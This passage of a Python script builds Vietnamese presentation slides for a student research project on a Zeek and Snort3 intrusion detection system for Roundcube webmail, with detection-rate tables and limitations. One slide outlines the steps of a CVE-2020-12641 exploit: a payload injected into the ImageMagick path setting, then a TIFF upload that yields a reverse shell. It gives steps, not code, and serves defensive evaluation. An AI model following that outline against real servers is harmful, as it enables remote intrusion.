shp2.fill.solid(); shp2.fill.fore_color.rgb = C_RED; shp2.line.fill.background()
txt(s, "💀  ex1.py  (499 dòng – CVE-2020-12641)", 7.05, 1.6, 5.8, 0.55,
    size=17, bold=True, color=C_RED)
ex1 = [
    "Step 1: Enable installer (Docker)",
    "Step 2: POST _im_convert_path = payload",
    "Step 3: Login + lấy CSRF token",
    "Step 4: Upload TIFF → trigger ImageMagick",
    "Step 5: Nhận reverse shell port 4444",
    "",
    "→ Zeek ghi POST body đầy đủ",
    "→ Snort: PHP code injection  HIGH",
    "→ Class: web-application-attack",
]
txt_multi(s, ex1, 7.05, 2.25, 5.7, 5.0, size=15, color=C_WHITE)

# ══════════════════════════════════════════════════════════════
# SLIDE 12 – KẾT QUẢ THỬ NGHIỆM
# ══════════════════════════════════════════════════════════════
s = slide()
bg(s)
header_bar(s, "Kết Quả Thử Nghiệm", "32 kịch bản – Tỷ lệ phát hiện 87.5%", C_GREEN)
accent_bar(s, 7.42, C_GREEN)
slide_num(s, 12)

img_placeholder(s, 0.35, 1.4, 6.5, 5.85, "Bar chart tỷ lệ phát hiện theo loại tấn công")

prompts['Slide 12'] = """Vẽ biểu đồ cột ngang (horizontal bar chart) tỷ lệ phát hiện tấn công, nền tối #0D1B3E:

Trục Y (từ trên xuống):
SQL Injection        100% ████████████████ xanh lá
XSS                  100% ████████████████ xanh lá
Path Traversal       100% ████████████████ xanh lá
Command Injection    100% ████████████████ xanh lá
RCE CVE-2020-12641  100% ████████████████ xanh lá
RFI / LFI            75%  ████████████     vàng
Reconnaissance       67%  ██████████       cam
Brute Force          67%  ██████████       cam

Trục X: 0% → 100%, bước 25%
Đường kẻ dọc màu trắng đứt tại 87.5% + label "Overall: 87.5%"
Số % ghi ở đầu mỗi thanh (màu trắng, bold)
Tiêu đề to: "Attack Detection Rate"
Phụ đề nhỏ: "32 test scenarios | Zeek + Snort3 Community Rules"
Font Segoe UI. Kích thước 1200x800px (portrait-ish)."""

# Bảng chi tiết bên phải
headers_col = ["Loại tấn công", "Phát hiện", "Tỷ lệ"]
rows_data = [
    ("SQL Injection",       "5/5",  "100%", C_GREEN),
    ("XSS",                 "5/5",  "100%", C_GREEN),
    ("Path Traversal",      "5/5",  "100%", C_GREEN),
    ("Command Injection",   "3/3",  "100%", C_GREEN),
    ("RCE (CVE-2020-12641)","1/1",  "100%", C_GREEN),
    ("RFI/LFI",             "3/4",  "75%",  C_YELLOW),
    ("Reconnaissance",      "4/6",  "67%",  C_ORANGE),
    ("Brute Force",         "2/3",  "67%",  C_ORANGE),
    ("TỔNG CỘNG",           "28/32","87.5%",C_CYAN),
]
# Header
box(s, 7.1, 1.45, 5.9, 0.55, C_BLUE)
for ci, hdr in enumerate(headers_col):
    ww = [2.7, 1.2, 1.2]
    xx = [7.15, 9.85, 11.05]
    txt(s, hdr, xx[ci], 1.52, ww[ci], 0.42, size=14, bold=True,
        color=C_WHITE, align=PP_ALIGN.CENTER)

for i, (name, det, pct, col) in enumerate(rows_data):
    y = 2.1 + i * 0.61
    bg_col = C_CARD if i < 8 else RGBColor(0x0A, 0x2A, 0x3A)
    box(s, 7.1, y, 5.9, 0.55, bg_col)
    txt(s, name, 7.15, y+0.06, 2.65, 0.43, size=13, color=C_WHITE if i<8 else C_CYAN, bold=(i==8))
    txt(s, det,  9.85, y+0.06, 1.15, 0.43, size=13, color=col,   bold=(i==8), align=PP_ALIGN.CENTER)
    txt(s, pct,  11.05,y+0.06, 1.12, 0.43, size=13, color=col,   bold=(i==8), align=PP_ALIGN.CENTER)

# ══════════════════════════════════════════════════════════════
# SLIDE 13 – ĐIỂM MẠNH & HẠN CHẾ
# ══════════════════════════════════════════════════════════════
s = slide()
bg(s)
header_bar(s, "Điểm Mạnh & Hạn Chế")
accent_bar(s, 7.42, C_CYAN)
slide_num(s, 13)

# Strengths
box(s, 0.3, 1.45, 6.1, 5.85, C_CARD)
shp = s.shapes.add_shape(1, Inches(0.3), Inches(1.45), Inches(6.1), Inches(0.09))
shp.fill.solid(); shp.fill.fore_color.rgb = C_GREEN; shp.line.fill.background()
txt(s, "✅  Điểm mạnh", 0.5, 1.6, 5.5, 0.5, size=18, bold=True, color=C_GREEN)
strengths = [
    "▶  87.5% detection rate / 32 kịch bản",
    "▶  100% phát hiện SQLi, XSS, Path Traversal,\n    Command Injection, RCE",
    "▶  POST body capture – phát hiện tấn công\n    ẩn trong form data",
    "▶  Passive monitoring – không ảnh hưởng\n    hiệu suất Roundcube",
    "▶  4.017 Snort rules – phủ rộng vector tấn công",
    "▶  Dashboard realtime + CLI offline analyzer",
    "▶  Portable – 100% Docker",
]
txt_multi(s, strengths, 0.5, 2.2, 5.7, 5.0, size=14, color=C_WHITE)

# Limitations
box(s, 6.85, 1.45, 6.1, 5.85, C_CARD)
shp2 = s.shapes.add_shape(1, Inches(6.85), Inches(1.45), Inches(6.1), Inches(0.09))
shp2.fill.solid(); shp2.fill.fore_color.rgb = C_RED; shp2.line.fill.background()
txt(s, "❌  Hạn chế", 7.05, 1.6, 5.5, 0.5, size=18, bold=True, color=C_RED)
limits = [
    "▶  IDS chỉ phát hiện – không tự chặn (IPS)",
    "▶  Giới hạn 4KB POST body – payload lớn\n    bị cắt",
    "▶  Không giải mã HTTPS/TLS",
    "▶  Signature-based – không phát hiện\n    zero-day",
    "▶  False positives cần tinh chỉnh thêm",
    "▶  Recon nhẹ khó phân biệt với traffic\n    hợp pháp",
]
txt_multi(s, limits, 7.05, 2.2, 5.7, 5.0, size=14, color=C_WHITE)

# ══════════════════════════════════════════════════════════════
# SLIDE 14 – HƯỚNG PHÁT TRIỂN
# ══════════════════════════════════════════════════════════════
s = slide()
bg(s)
header_bar(s, "Hướng Phát Triển")
accent_bar(s, 7.42, C_CYAN)
slide_num(s, 14)

future = [
    ("🤖", "Machine Learning",    "Anomaly detection – LSTM/Autoencoder\nPhát hiện zero-day, giảm false positive",   C_BLUE),
    ("🛡️", "Nâng cấp IPS",       "Chặn tự động HIGH severity\niptables / Nginx ACL tích hợp",                      C_RED),
    ("🔐", "Hỗ trợ HTTPS",       "TLS termination proxy (HAProxy)\nPhân tích traffic mã hóa",                       C_GREEN),
    ("📨", "Alert realtime",      "Notification qua Telegram / Email\nKhi phát hiện tấn công HIGH",                  C_ORANGE),
    ("📊", "ELK Stack",           "Elasticsearch + Kibana\nBig data log analysis",                                    C_YELLOW),
    ("📱", "Mobile Dashboard",    "Ứng dụng giám sát từ điện thoại\nPush notification",                              C_CYAN),
]
for i, (icon, title, body, col) in enumerate(future):
    r, c_idx = divmod(i, 3)
    bullet_card(s, 0.3 + c_idx*4.35, 1.45 + r*2.9, 4.1, 2.65, icon, title, body, col)

# ══════════════════════════════════════════════════════════════
# SLIDE 15 – KẾT LUẬN
# ══════════════════════════════════════════════════════════════
s = slide()
bg(s, C_NAVY)
accent_bar(s, 0, C_BLUE)
accent_bar(s, 7.42, C_CYAN)
slide_num(s, 15)

txt(s, "KẾT LUẬN", 0.5, 0.95, 12.3, 0.75,
    size=36, bold=True, color=C_WHITE, align=PP_ALIGN.CENTER)
box(s, 2.0, 1.7, 9.3, 0.06, C_CYAN)

summary = [
    "✅  Hệ thống IDS hoàn chỉnh triển khai 100% trên Docker",
    "✅  Zeek + module HTTPPostBody bắt toàn bộ HTTP traffic kể cả POST body",
    "✅  Snort3 Rule Engine (4.017 luật) phát hiện SQLi, XSS, RCE, Traversal...",
    "✅  Dashboard realtime: biểu đồ + alerts phân loại HIGH / MEDIUM / LOW",
    "✅  Tỷ lệ phát hiện 87.5% – 100% với các tấn công nguy hiểm nhất",
]
txt_multi(s, summary, 0.6, 1.9, 12.1, 3.2, size=20, color=C_WHITE)

box(s, 0.4, 5.25, 12.5, 1.9, C_CARD)
txt(s, "Đề tài đóng góp một giải pháp IDS thực tiễn, portable và dễ mở rộng\ncho việc giám sát bảo mật ứng dụng webmail trong môi trường tổ chức.",
    0.7, 5.4, 12.0, 1.6, size=19, color=C_CYAN, align=PP_ALIGN.CENTER)

txt(s, "Phan Thanh Tùng  |  NCKH 2026  |  Học viện Kỹ thuật Quân sự",
    0.5, 7.08, 12.3, 0.4, size=14, color=C_LGRAY, align=PP_ALIGN.CENTER)

# ══════════════════════════════════════════════════════════════
# LƯU FILE
# ══════════════════════════════════════════════════════════════
out = r"D:\DoiMay\NCKH\slide_nckh.pptx"
prs.save(out)
print(f"Saved: {out}")
print(f"Slides: {len(prs.slides)}")

# ══════════════════════════════════════════════════════════════
# IN PROMPTS GEMINI
# ══════════════════════════════════════════════════════════════
print("\n" + "="*60)
for key, val in prompts.items():
    print(f"\n=== PROMPT – {key} ===")
    print(val)
